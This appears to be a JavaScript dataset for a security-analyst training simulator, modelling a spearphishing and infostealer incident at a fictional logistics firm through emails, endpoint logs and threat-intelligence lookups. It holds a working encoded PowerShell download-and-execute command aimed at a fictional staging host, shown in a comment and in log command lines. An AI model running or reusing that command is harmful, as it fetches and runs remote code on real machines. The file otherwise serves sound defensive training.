/* ==========================================================================
   SENTINEL OS // Case 01 Dataset (INC-2026-01)
   "Finance Desk Spearphishing & InfoStealer"
   100% Cross-Tool Consistent Data for Mail, LogViewer, OSINT Browser & CLI
   ========================================================================== */

(function (global) {
  'use strict';

  const CTIOS = global.CTIOS;
  if (!CTIOS) {
    console.error('[case01.js] window.CTIOS is not loaded.');
    return;
  }

  // Real UTF-16LE PowerShell -EncodedCommand Base64 string.
  // Decodes to:
  // $u='https://cdn-eu-settlements.top/stage2/svc_host.exe';$p="$env:APPDATA\Microsoft\svc_host.exe";(New-Object Net.WebClient).DownloadFile($u,$p);Start-Process $p -WindowStyle Hidden
  const PS_ENCODED_CMD =
    'JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AYwBkAG4ALQBlAHUALQBzAGUAdAB0AGwAZQBtAGUAbgB0AHMALgB0AG8AcAAvAHMAdABhAGcAZQAyAC8AcwB2AGMAXwBoAG8AcwB0AC4AZQB4AGUAJwA7ACQAcAA9ACIAJABlAG4AdgA6AEEAUABQAEQAQQBUAEEAXABNAGkAYwByAG8AcwBvAGYAdABcAHMAdgBjAF8AaABvAHMAdAAuAGUAeABlACIAOwAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQARgBpAGwAZQAoACQAdQAsACQAcAApADsAUwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgACQAcAAgAC0AVwBpAG4AZABvAHcAUwB0AHkAbABlACAASABpAGQAZABlAG4A';

  /**
   * Normalizes defanged or URL-wrapped IOCs (IP, domain, or SHA-256 hash).
   * Handles [.], (.), hxxp://, hxxps://, paths, ports, and whitespace.
   */
  function normalizeIndicator(raw) {
    if (!raw) return '';
    let s = String(raw).trim();
    // Strip surrounding quotes/brackets
    s = s.replace(/^["'`<\s]+|["'`>\s]+$/g, '');
    // Refang common notations
    s = s.replace(/hxxps?:\/\//gi, 'http://');
    s = s.replace(/\[\.\]/g, '.').replace(/\(\.\)/g, '.').replace(/\{\.\}/g, '.');
    s = s.replace(/\[:\]/g, ':');
    // If it looks like a URL, extract hostname
    if (/^https?:\/\//i.test(s)) {
      s = s.replace(/^https?:\/\//i, '');
      s = s.split('/')[0];
    } else if (s.includes('/') && !/^[a-f0-9]{64}$/i.test(s)) {
      s = s.split('/')[0];
    }
    // Strip trailing port (e.g., 91.215.85.142:8443)
    if (/^[^:]+:\d+$/.test(s)) {
      s = s.split(':')[0];
    }
    // Strip trailing dot on FQDN
    s = s.replace(/\.$/, '');
    return s.toLowerCase();
  }

  /* ------------------------------------------------------------------------
     1. Mail Client Dataset (Inbox + Raw .eml Headers)
     ------------------------------------------------------------------------ */
  const emails = [
    {
      id: 'mail-001',
      folder: 'Inbox',
      unread: true,
      escalated: true,
      fromName: 'NordicFreight Billing',
      fromEmail: 'billing@nordicfreight.eu',
      to: 'm.keller@meridian-logistics.eu',
      cc: 'ap-desk@meridian-logistics.eu',
      subject: 'URGENT: Overdue Q4 Freight Settlement #NF-90418',
      date: '2026-11-29 08:41 UTC',
      dateHeader: 'Sun, 29 Nov 2026 08:41:12 +0000',
      snippet: 'Please review the attached final settlement invoice prior to 12:00 CET to avoid customs hold...',
      body:
        'Dear Martin,\n\n' +
        'Our accounting system indicates that Q4 consolidated freight settlement #NF-90418 (EUR 48,720.00) remains unpaid past the 14-day grace period.\n\n' +
        'To prevent an automated customs release hold on your Hamburg port shipments scheduled for Monday morning, please review the attached settlement statement and confirm wire remittance before 12:00 CET today.\n\n' +
        'If there is any discrepancy in the tariff breakdown, reply directly to this message with your updated PO reference.\n\n' +
        'Regards,\n' +
        'Accounts Receivable Desk\n' +
        'NordicFreight Europe AB',
      attachments: [
        {
          filename: 'Invoice_Q4_Settlement.pdf.lnk',
          size: '4.2 KB',
          mimeType: 'application/x-ms-shortcut',
          sha256: 'a7f4c912d83e6b05f19428c7a3d6e1094b82f5c31e7a9d40b62c8f15e3a47d92'
        }
      ],
      rawSource:
        'Delivered-To: m.keller@meridian-logistics.eu\n' +
        'Received: by mx01.meridian-logistics.eu (Postfix, from userid 1001)\n' +
        '        id 7B4C120F8A; Sun, 29 Nov 2026 08:41:14 +0000 (UTC)\n' +
        'Received: from mail.nordic-invoicing-eu.com (mail.nordic-invoicing-eu.com [194.87.139.214])\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 4C91A02E11\n' +
        '        for <m.keller@meridian-logistics.eu>; Sun, 29 Nov 2026 08:41:13 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=fail (meridian-logistics.eu: domain of billing@nordicfreight.eu does not designate 194.87.139.214 as permitted sender)\n' +
        '        smtp.mailfrom=dispatch@nordic-invoicing-eu.com;\n' +
        '        dkim=fail reason="signature verification failed" header.d=nordicfreight.eu header.s=s2025;\n' +
        '        dmarc=fail (p=NONE sp=NONE dis=NONE) header.from=nordicfreight.eu\n' +
        'Return-Path: <dispatch@nordic-invoicing-eu.com>\n' +
        'From: "NordicFreight Billing" <billing@nordicfreight.eu>\n' +
        'Reply-To: settlements@nordic-invoicing-eu.com\n' +
        'To: m.keller@meridian-logistics.eu\n' +
        'Cc: ap-desk@meridian-logistics.eu\n' +
        'Subject: URGENT: Overdue Q4 Freight Settlement #NF-90418\n' +
        'Date: Sun, 29 Nov 2026 08:41:12 +0000\n' +
        'Message-ID: <20261129084112.9941A@mail.nordic-invoicing-eu.com>\n' +
        'X-Mailer: PHPMailer 6.8.1\n' +
        'X-Originating-IP: [194.87.139.214]\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: multipart/mixed; boundary="----=_Part_44182_901223"\n\n' +
        '------=_Part_44182_901223\n' +
        'Content-Type: text/plain; charset="UTF-8"\n\n' +
        'Dear Martin,\n' +
        'Our accounting system indicates that Q4 consolidated freight settlement #NF-90418 (EUR 48,720.00) remains unpaid...\n\n' +
        '------=_Part_44182_901223\n' +
        'Content-Type: application/octet-stream; name="Invoice_Q4_Settlement.pdf.lnk"\n' +
        'Content-Disposition: attachment; filename="Invoice_Q4_Settlement.pdf.lnk"\n' +
        'Content-Transfer-Encoding: base64\n' +
        'X-Attachment-SHA256: a7f4c912d83e6b05f19428c7a3d6e1094b82f5c31e7a9d40b62c8f15e3a47d92'
    },
    {
      id: 'mail-002',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'Elena Vance (Finance)',
      fromEmail: 'e.vance@meridian-logistics.eu',
      to: 'm.keller@meridian-logistics.eu',
      cc: '',
      subject: 'Re: November Ledger Reconciliation',
      date: '2026-11-29 08:12 UTC',
      dateHeader: 'Sun, 29 Nov 2026 08:12:04 +0000',
      snippet: 'Thanks Martin, I checked the portal on nordicfreight.eu and our October batch cleared...',
      body:
        'Hi Martin,\n\n' +
        'Thanks for sending over the draft ledger export. I checked the official vendor portal on nordicfreight.eu earlier this week and confirmed our October container batch cleared on time.\n\n' +
        'Let us review the remaining November line items during the 10:30 CET finance sync.\n\n' +
        'Best,\n' +
        'Elena Vance\n' +
        'Senior Controller, Meridian Logistics GmbH',
      attachments: [],
      rawSource:
        'Delivered-To: m.keller@meridian-logistics.eu\n' +
        'Received: from mail-int02.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 2E18F0041C\n' +
        '        for <m.keller@meridian-logistics.eu>; Sun, 29 Nov 2026 08:12:05 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass (meridian-logistics.eu: domain of e.vance@meridian-logistics.eu designates 10.42.0.10 as permitted sender);\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <e.vance@meridian-logistics.eu>\n' +
        'From: "Elena Vance" <e.vance@meridian-logistics.eu>\n' +
        'To: m.keller@meridian-logistics.eu\n' +
        'Subject: Re: November Ledger Reconciliation\n' +
        'Date: Sun, 29 Nov 2026 08:12:04 +0000\n' +
        'Message-ID: <20261129081204.61B0@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'mail-003',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'IT Infrastructure',
      fromEmail: 'it-ops@meridian-logistics.eu',
      to: 'all-staff@meridian-logistics.eu',
      cc: '',
      subject: 'Scheduled Maintenance: EU-Central VPN Gateway Patch',
      date: '2026-11-29 07:15 UTC',
      dateHeader: 'Sun, 29 Nov 2026 07:15:00 +0000',
      snippet: 'Routine firmware maintenance on the EU-Central VPN concentrator completed without impact...',
      body:
        'Hello Team,\n\n' +
        'Routine security patching on the EU-Central VPN gateway completed at 06:45 UTC with zero downtime.\n\n' +
        'Workstations running Windows 11 Enterprise will receive standard monthly cumulative updates from Microsoft Windows Update (download.windowsupdate.com) over the next 24 hours. No reboot is required during business hours.\n\n' +
        'Service health dashboard: https://meridian-logistics.eu/status\n\n' +
        'IT Infrastructure & Network Operations',
      attachments: [],
      rawSource:
        'Delivered-To: m.keller@meridian-logistics.eu\n' +
        'Received: from mail-int01.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 1A02D8819F\n' +
        '        for <all-staff@meridian-logistics.eu>; Sun, 29 Nov 2026 07:15:01 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=it-ops@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <it-ops@meridian-logistics.eu>\n' +
        'From: "IT Infrastructure" <it-ops@meridian-logistics.eu>\n' +
        'To: all-staff@meridian-logistics.eu\n' +
        'Subject: Scheduled Maintenance: EU-Central VPN Gateway Patch\n' +
        'Date: Sun, 29 Nov 2026 07:15:00 +0000\n' +
        'Message-ID: <20261129071500.108C@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: text/plain; charset="UTF-8"'
    },
    {
      id: 'mail-004',
      folder: 'Inbox',
      unread: false,
      escalated: false,
      fromName: 'HR People Operations',
      fromEmail: 'hr@meridian-logistics.eu',
      to: 'all-staff@meridian-logistics.eu',
      cc: '',
      subject: 'Reminder: Q4 Expense Cut-off & Holiday Schedule',
      date: '2026-11-28 16:40 UTC',
      dateHeader: 'Sat, 28 Nov 2026 16:40:22 +0000',
      snippet: 'Please submit all Q4 travel and client expense receipts by December 11th...',
      body:
        'Hi Everyone,\n\n' +
        'A quick reminder that all Q4 travel and client expense reports must be submitted in the HR portal before Friday, 11 December at 17:00 CET.\n\n' +
        'The updated 2026 corporate expense guidelines are attached for reference.\n\n' +
        'Kind regards,\n' +
        'People Operations Team',
      attachments: [
        {
          filename: 'Q4_Expense_Policy_2026.pdf',
          size: '218 KB',
          mimeType: 'application/pdf',
          sha256: '4d91a6b3c80e2f7159a4b0c6e8123f4d7b2a9e01c5f83d6a4e1b7c920f3a8d14'
        }
      ],
      rawSource:
        'Delivered-To: m.keller@meridian-logistics.eu\n' +
        'Received: from mail-int01.meridian-logistics.eu (10.42.0.10)\n' +
        '        by mx01.meridian-logistics.eu (ESMTP) with ESMTPS id 9F77B1203E\n' +
        '        for <all-staff@meridian-logistics.eu>; Sat, 28 Nov 2026 16:40:23 +0000 (UTC)\n' +
        'Authentication-Results: mx01.meridian-logistics.eu;\n' +
        '        spf=pass smtp.mailfrom=hr@meridian-logistics.eu;\n' +
        '        dkim=pass header.d=meridian-logistics.eu header.s=corp2026;\n' +
        '        dmarc=pass (p=REJECT) header.from=meridian-logistics.eu\n' +
        'Return-Path: <hr@meridian-logistics.eu>\n' +
        'From: "HR People Operations" <hr@meridian-logistics.eu>\n' +
        'To: all-staff@meridian-logistics.eu\n' +
        'Subject: Reminder: Q4 Expense Cut-off & Holiday Schedule\n' +
        'Date: Sat, 28 Nov 2026 16:40:22 +0000\n' +
        'Message-ID: <20261128164022.44A1@meridian-logistics.eu>\n' +
        'MIME-Version: 1.0\n' +
        'Content-Type: multipart/mixed; boundary="----=_Part_19002_882110"\n\n' +
        '------=_Part_19002_882110\n' +
        'Content-Type: application/pdf; name="Q4_Expense_Policy_2026.pdf"\n' +
        'X-Attachment-SHA256: 4d91a6b3c80e2f7159a4b0c6e8123f4d7b2a9e01c5f83d6a4e1b7c920f3a8d14'
    }
  ];

  /* ------------------------------------------------------------------------
     2. SIEM / Endpoint Telemetry Logs (Noise + Attack Chain)
     ------------------------------------------------------------------------ */
  const logs = [
    {
      id: 'EVT-9001',
      timestamp: '2026-11-29 08:38:11.204',
      host: 'FIN-WKSTN-04',
      eventType: 'Process',
      source: 'chrome.exe',
      details: 'Started Chrome renderer process (PID 4112) --type=renderer',
      payload: {
        event_id: 'EVT-9001',
        event_type: 'ProcessCreate',
        timestamp_utc: '2026-11-29T08:38:11.204Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        user: 'MERIDIAN\\m.keller',
        process_name: 'chrome.exe',
        pid: 4112,
        parent_process: 'chrome.exe',
        parent_pid: 3820,
        image_path: 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
        command_line: '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer --lang=en-US',
        sha256: '8b2c4e190a7f5d2211e0c4f8a92b33d10c5e77f2a1b4d8e9c0f3a2b1d4e5f601'
      }
    },
    {
      id: 'EVT-9002',
      timestamp: '2026-11-29 08:39:04.881',
      host: 'FIN-WKSTN-04',
      eventType: 'DNS',
      source: 'slack.exe',
      details: 'Query A edgeapi.slack.com -> 54.230.149.82',
      payload: {
        event_id: 'EVT-9002',
        event_type: 'DnsQuery',
        timestamp_utc: '2026-11-29T08:39:04.881Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        process_name: 'slack.exe',
        pid: 5104,
        query_name: 'edgeapi.slack.com',
        query_type: 'A',
        response_code: 'NOERROR',
        resolved_ips: ['54.230.149.82']
      }
    },
    {
      id: 'EVT-9003',
      timestamp: '2026-11-29 08:39:05.112',
      host: 'FIN-WKSTN-04',
      eventType: 'Network',
      source: 'slack.exe',
      details: 'TCP 10.42.14.88:52410 -> 54.230.149.82:443 (TLSv1.3, 14.2 KB)',
      payload: {
        event_id: 'EVT-9003',
        event_type: 'NetworkConnect',
        timestamp_utc: '2026-11-29T08:39:05.112Z',
        host: 'FIN-WKSTN-04',
        process_name: 'slack.exe',
        pid: 5104,
        protocol: 'TCP',
        src_ip: '10.42.14.88',
        src_port: 52410,
        dst_ip: '54.230.149.82',
        dst_port: 443,
        dst_hostname: 'edgeapi.slack.com',
        bytes_sent: 3840,
        bytes_recv: 10720
      }
    },
    {
      id: 'EVT-9004',
      timestamp: '2026-11-29 08:40:19.440',
      host: 'FIN-WKSTN-04',
      eventType: 'DNS',
      source: 'svchost.exe',
      details: 'Query A download.windowsupdate.com -> 20.190.159.68',
      payload: {
        event_id: 'EVT-9004',
        event_type: 'DnsQuery',
        timestamp_utc: '2026-11-29T08:40:19.440Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        process_name: 'svchost.exe',
        pid: 1480,
        service: 'wuauserv',
        query_name: 'download.windowsupdate.com',
        query_type: 'A',
        response_code: 'NOERROR',
        resolved_ips: ['20.190.159.68']
      }
    },
    {
      id: 'EVT-9005',
      timestamp: '2026-11-29 08:40:20.015',
      host: 'FIN-WKSTN-04',
      eventType: 'Network',
      source: 'UsoClient.exe',
      details: 'TCP 10.42.14.88:52441 -> 20.190.159.68:443 (Windows Update Check)',
      payload: {
        event_id: 'EVT-9005',
        event_type: 'NetworkConnect',
        timestamp_utc: '2026-11-29T08:40:20.015Z',
        host: 'FIN-WKSTN-04',
        process_name: 'UsoClient.exe',
        pid: 6012,
        protocol: 'TCP',
        src_ip: '10.42.14.88',
        src_port: 52441,
        dst_ip: '20.190.159.68',
        dst_port: 443,
        dst_hostname: 'download.windowsupdate.com',
        bytes_sent: 1120,
        bytes_recv: 8420
      }
    },
    {
      id: 'EVT-9006',
      timestamp: '2026-11-29 08:41:15.602',
      host: 'FIN-WKSTN-04',
      eventType: 'Network',
      source: 'outlook.exe',
      details: 'TCP 10.42.14.88:52468 -> 52.98.164.18:443 (Exchange Sync)',
      payload: {
        event_id: 'EVT-9006',
        event_type: 'NetworkConnect',
        timestamp_utc: '2026-11-29T08:41:15.602Z',
        host: 'FIN-WKSTN-04',
        process_name: 'outlook.exe',
        pid: 6280,
        protocol: 'TCP',
        src_ip: '10.42.14.88',
        src_port: 52468,
        dst_ip: '52.98.164.18',
        dst_port: 443,
        dst_hostname: 'outlook.office365.com',
        bytes_sent: 2450,
        bytes_recv: 19680
      }
    },
    {
      id: 'EVT-9007',
      timestamp: '2026-11-29 08:42:08.019',
      host: 'FIN-WKSTN-04',
      eventType: 'DNS',
      source: 'chrome.exe',
      details: 'Query A nordicfreight.eu -> 185.199.108.153',
      payload: {
        event_id: 'EVT-9007',
        event_type: 'DnsQuery',
        timestamp_utc: '2026-11-29T08:42:08.019Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        process_name: 'chrome.exe',
        pid: 3820,
        query_name: 'nordicfreight.eu',
        query_type: 'A',
        response_code: 'NOERROR',
        resolved_ips: ['185.199.108.153']
      }
    },
    {
      id: 'EVT-9008',
      timestamp: '2026-11-29 08:43:14.118',
      host: 'FIN-WKSTN-04',
      eventType: 'Process',
      source: 'outlook.exe',
      details: 'Opened attachment C:\\Users\\m.keller\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Invoice_Q4_Settlement.pdf.lnk',
      payload: {
        event_id: 'EVT-9008',
        event_type: 'FileOpen / ShellExecute',
        timestamp_utc: '2026-11-29T08:43:14.118Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        user: 'MERIDIAN\\m.keller',
        process_name: 'outlook.exe',
        pid: 6280,
        target_file: 'C:\\Users\\m.keller\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Invoice_Q4_Settlement.pdf.lnk',
        target_sha256: 'a7f4c912d83e6b05f19428c7a3d6e1094b82f5c31e7a9d40b62c8f15e3a47d92'
      }
    },
    {
      id: 'EVT-9009',
      timestamp: '2026-11-29 08:43:14.940',
      host: 'FIN-WKSTN-04',
      eventType: 'Process',
      source: 'cmd.exe',
      details: 'Parent: outlook.exe (PID 6280) -> cmd.exe /c start /min powershell.exe -NoP -NonI -W Hidden -EncodedCommand ...',
      payload: {
        event_id: 'EVT-9009',
        event_type: 'ProcessCreate',
        timestamp_utc: '2026-11-29T08:43:14.940Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        user: 'MERIDIAN\\m.keller',
        process_name: 'cmd.exe',
        pid: 7412,
        parent_process: 'outlook.exe',
        parent_pid: 6280,
        image_path: 'C:\\Windows\\System32\\cmd.exe',
        command_line: 'C:\\Windows\\System32\\cmd.exe /c start /min powershell.exe -NoP -NonI -W Hidden -EncodedCommand ' + PS_ENCODED_CMD
      }
    },
    {
      id: 'EVT-9010',
      timestamp: '2026-11-29 08:43:15.302',
      host: 'FIN-WKSTN-04',
      eventType: 'Process',
      source: 'powershell.exe',
      details: 'Parent: cmd.exe (PID 7412) -> powershell.exe -NoP -NonI -W Hidden -EncodedCommand JAB1AD0AJwBoAHQAdABwAHMA...',
      payload: {
        event_id: 'EVT-9010',
        event_type: 'ProcessCreate',
        timestamp_utc: '2026-11-29T08:43:15.302Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        user: 'MERIDIAN\\m.keller',
        process_name: 'powershell.exe',
        pid: 7488,
        parent_process: 'cmd.exe',
        parent_pid: 7412,
        image_path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
        encoded_argument: PS_ENCODED_CMD,
        command_line: 'powershell.exe -NoP -NonI -W Hidden -EncodedCommand ' + PS_ENCODED_CMD
      }
    },
    {
      id: 'EVT-9011',
      timestamp: '2026-11-29 08:43:17.810',
      host: 'FIN-WKSTN-04',
      eventType: 'DNS',
      source: 'powershell.exe',
      details: 'Query A cdn-eu-settlements.top -> 91.215.85.142',
      payload: {
        event_id: 'EVT-9011',
        event_type: 'DnsQuery',
        timestamp_utc: '2026-11-29T08:43:17.810Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        process_name: 'powershell.exe',
        pid: 7488,
        query_name: 'cdn-eu-settlements.top',
        query_type: 'A',
        response_code: 'NOERROR',
        resolved_ips: ['91.215.85.142']
      }
    },
    {
      id: 'EVT-9012',
      timestamp: '2026-11-29 08:43:18.422',
      host: 'FIN-WKSTN-04',
      eventType: 'Network',
      source: 'powershell.exe',
      details: 'TCP 10.42.14.88:52503 -> 91.215.85.142:443 (HTTPS GET /stage2/svc_host.exe, 412.6 KB)',
      payload: {
        event_id: 'EVT-9012',
        event_type: 'NetworkConnect',
        timestamp_utc: '2026-11-29T08:43:18.422Z',
        host: 'FIN-WKSTN-04',
        process_name: 'powershell.exe',
        pid: 7488,
        protocol: 'TCP',
        src_ip: '10.42.14.88',
        src_port: 52503,
        dst_ip: '91.215.85.142',
        dst_port: 443,
        dst_hostname: 'cdn-eu-settlements.top',
        http_method: 'GET',
        url_path: '/stage2/svc_host.exe',
        bytes_sent: 512,
        bytes_recv: 422504
      }
    },
    {
      id: 'EVT-9013',
      timestamp: '2026-11-29 08:43:20.095',
      host: 'FIN-WKSTN-04',
      eventType: 'Process',
      source: 'svc_host.exe',
      details: 'Parent: powershell.exe (PID 7488) -> C:\\Users\\m.keller\\AppData\\Roaming\\Microsoft\\svc_host.exe',
      payload: {
        event_id: 'EVT-9013',
        event_type: 'ProcessCreate',
        timestamp_utc: '2026-11-29T08:43:20.095Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        user: 'MERIDIAN\\m.keller',
        process_name: 'svc_host.exe',
        pid: 7604,
        parent_process: 'powershell.exe',
        parent_pid: 7488,
        image_path: 'C:\\Users\\m.keller\\AppData\\Roaming\\Microsoft\\svc_host.exe',
        command_line: '"C:\\Users\\m.keller\\AppData\\Roaming\\Microsoft\\svc_host.exe"',
        signature_status: 'Unsigned',
        sha256: 'f19c4b72e8a03d651092c4e7b5a18d36c7e2049f8a1b5d3e6c902a4f7b8e1c53'
      }
    },
    {
      id: 'EVT-9014',
      timestamp: '2026-11-29 08:43:24.711',
      host: 'FIN-WKSTN-04',
      eventType: 'Process',
      source: 'MsMpEng.exe',
      details: 'Windows Defender routine memory telemetry sweep completed',
      payload: {
        event_id: 'EVT-9014',
        event_type: 'ServiceTelemetry',
        timestamp_utc: '2026-11-29T08:43:24.711Z',
        host: 'FIN-WKSTN-04',
        process_name: 'MsMpEng.exe',
        pid: 2944,
        engine_version: '1.1.26100.4',
        status: 'ScanIdle'
      }
    },
    {
      id: 'EVT-9015',
      timestamp: '2026-11-29 08:43:29.184',
      host: 'FIN-WKSTN-04',
      eventType: 'Network',
      source: 'svc_host.exe',
      details: 'TCP 10.42.14.88:52519 -> 91.215.85.142:8443 (POST /gate/telemetry, 18.4 KB sent)',
      payload: {
        event_id: 'EVT-9015',
        event_type: 'NetworkConnect',
        timestamp_utc: '2026-11-29T08:43:29.184Z',
        host: 'FIN-WKSTN-04',
        process_name: 'svc_host.exe',
        pid: 7604,
        protocol: 'TCP',
        src_ip: '10.42.14.88',
        src_port: 52519,
        dst_ip: '91.215.85.142',
        dst_port: 8443,
        http_method: 'POST',
        url_path: '/gate/telemetry',
        user_agent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
        bytes_sent: 18842,
        bytes_recv: 214
      }
    },
    {
      id: 'EVT-9016',
      timestamp: '2026-11-29 08:44:02.509',
      host: 'FIN-WKSTN-04',
      eventType: 'DNS',
      source: 'chrome.exe',
      details: 'Query A meridian-logistics.eu -> 10.42.0.10',
      payload: {
        event_id: 'EVT-9016',
        event_type: 'DnsQuery',
        timestamp_utc: '2026-11-29T08:44:02.509Z',
        host: 'FIN-WKSTN-04',
        host_ip: '10.42.14.88',
        process_name: 'chrome.exe',
        pid: 3820,
        query_name: 'meridian-logistics.eu',
        query_type: 'A',
        response_code: 'NOERROR',
        resolved_ips: ['10.42.0.10']
      }
    },
    {
      id: 'EVT-9017',
      timestamp: '2026-11-29 08:44:29.660',
      host: 'FIN-WKSTN-04',
      eventType: 'Network',
      source: 'svc_host.exe',
      details: 'TCP 10.42.14.88:52544 -> 91.215.85.142:8443 (POST /gate/ping, 640 B sent)',
      payload: {
        event_id: 'EVT-9017',
        event_type: 'NetworkConnect',
        timestamp_utc: '2026-11-29T08:44:29.660Z',
        host: 'FIN-WKSTN-04',
        process_name: 'svc_host.exe',
        pid: 7604,
        protocol: 'TCP',
        src_ip: '10.42.14.88',
        src_port: 52544,
        dst_ip: '91.215.85.142',
        dst_port: 8443,
        http_method: 'POST',
        url_path: '/gate/ping',
        bytes_sent: 640,
        bytes_recv: 128
      }
    },
    {
      id: 'EVT-9018',
      timestamp: '2026-11-29 08:45:11.903',
      host: 'FIN-WKSTN-04',
      eventType: 'Process',
      source: 'TiWorker.exe',
      details: 'Windows Modules Installer Worker background maintenance check',
      payload: {
        event_id: 'EVT-9018',
        event_type: 'ProcessCreate',
        timestamp_utc: '2026-11-29T08:45:11.903Z',
        host: 'FIN-WKSTN-04',
        user: 'NT AUTHORITY\\SYSTEM',
        process_name: 'TiWorker.exe',
        pid: 8120,
        parent_process: 'svchost.exe',
        parent_pid: 1108,
        image_path: 'C:\\Windows\\WinSxS\\amd64_microsoft-windows-servicingstack\\TiWorker.exe',
        command_line: 'C:\\Windows\\WinSxS\\amd64_microsoft-windows-servicingstack\\TiWorker.exe -Embedding'
      }
    }
  ];

  /* ------------------------------------------------------------------------
     3. OSINT Intelligence Records (VirusTotal, WHOIS/RDAP, Shodan, DNS)
     ------------------------------------------------------------------------ */
  const virustotal = {
    // Malicious attachment (.lnk)
    'a7f4c912d83e6b05f19428c7a3d6e1094b82f5c31e7a9d40b62c8f15e3a47d92': {
      indicator: 'a7f4c912d83e6b05f19428c7a3d6e1094b82f5c31e7a9d40b62c8f15e3a47d92',
      type: 'File (SHA-256)',
      verdict: 'malicious',
      detections: 48,
      totalEngines: 72,
      label: 'Trojan.LNK.Downloader.Gen',
      metadata: {
        'File Name': 'Invoice_Q4_Settlement.pdf.lnk',
        'File Type': 'MS Windows Shortcut (LNK)',
        'File Size': '4.21 KB (4,312 bytes)',
        'First Submission': '2026-11-28 21:14:09 UTC',
        'Last Analysis': '2026-11-29 08:50:12 UTC',
        'Contacted Domain': 'cdn-eu-settlements.top'
      },
      tags: ['lnk', 'phishing', 'powershell-encoded', 'downloader', 'lumma-dropper'],
      vendors: [
        { engine: 'Microsoft', result: 'TrojanDownloader:Win32/LnkCmd.A' },
        { engine: 'CrowdStrike Falcon', result: 'malicious_confidence_100%' },
        { engine: 'ESET-NOD32', result: 'LNK/TrojanDownloader.Agent.GQ' },
        { engine: 'Kaspersky', result: 'HEUR:Trojan-Downloader.WinLNK.PowRun.gen' },
        { engine: 'SentinelOne', result: 'Static AI - Malicious LNK' },
        { engine: 'BitDefender', result: 'Trojan.LNK.Dropper.419' }
      ]
    },
    // Malicious stage-2 payload (svc_host.exe)
    'f19c4b72e8a03d651092c4e7b5a18d36c7e2049f8a1b5d3e6c902a4f7b8e1c53': {
      indicator: 'f19c4b72e8a03d651092c4e7b5a18d36c7e2049f8a1b5d3e6c902a4f7b8e1c53',
      type: 'File (SHA-256)',
      verdict: 'malicious',
      detections: 56,
      totalEngines: 72,
      label: 'Infostealer.LummaC2.Win32',
      metadata: {
        'File Name': 'svc_host.exe',
        'File Type': 'Win32 EXE (PE32)',
        'File Size': '412.6 KB (422,504 bytes)',
        'Signature': 'Unsigned',
        'First Submission': '2026-11-27 14:05:33 UTC',
        'Contacted IP': '91.215.85.142:8443'
      },
      tags: ['peexe', 'lumma-stealer', 'credential-theft', 'browser-harvest', 'c2-beacon'],
      vendors: [
        { engine: 'Microsoft', result: 'PWS:Win32/LummaStealer!MTB' },
        { engine: 'CrowdStrike Falcon', result: 'Win/malicious_confidence_100%' },
        { engine: 'ESET-NOD32', result: 'Win32/Spy.Lumma.CD' },
        { engine: 'Kaspersky', result: 'Trojan-PSW.Win32.Lumma.gen' },
        { engine: 'SentinelOne', result: 'Static AI - Suspicious PE' },
        { engine: 'Sophos', result: 'Mal/Lumma-B' }
      ]
    },
    // Benign HR PDF hash
    '4d91a6b3c80e2f7159a4b0c6e8123f4d7b2a9e01c5f83d6a4e1b7c920f3a8d14': {
      indicator: '4d91a6b3c80e2f7159a4b0c6e8123f4d7b2a9e01c5f83d6a4e1b7c920f3a8d14',
      type: 'File (SHA-256)',
      verdict: 'clean',
      detections: 0,
      totalEngines: 72,
      label: 'Clean Document',
      metadata: {
        'File Name': 'Q4_Expense_Policy_2026.pdf',
        'File Type': 'PDF Document (v1.7)',
        'File Size': '218.0 KB',
        'First Submission': '2026-11-28 16:45:00 UTC',
        'Last Analysis': '2026-11-29 06:10:00 UTC',
        'Macros / JS': 'None detected'
      },
      tags: ['pdf', 'clean', 'corporate-doc'],
      vendors: [
        { engine: 'Microsoft', result: 'Undetected' },
        { engine: 'CrowdStrike Falcon', result: 'Undetected' },
        { engine: 'ESET-NOD32', result: 'Undetected' },
        { engine: 'Kaspersky', result: 'Undetected' }
      ]
    },
    // C2 domain
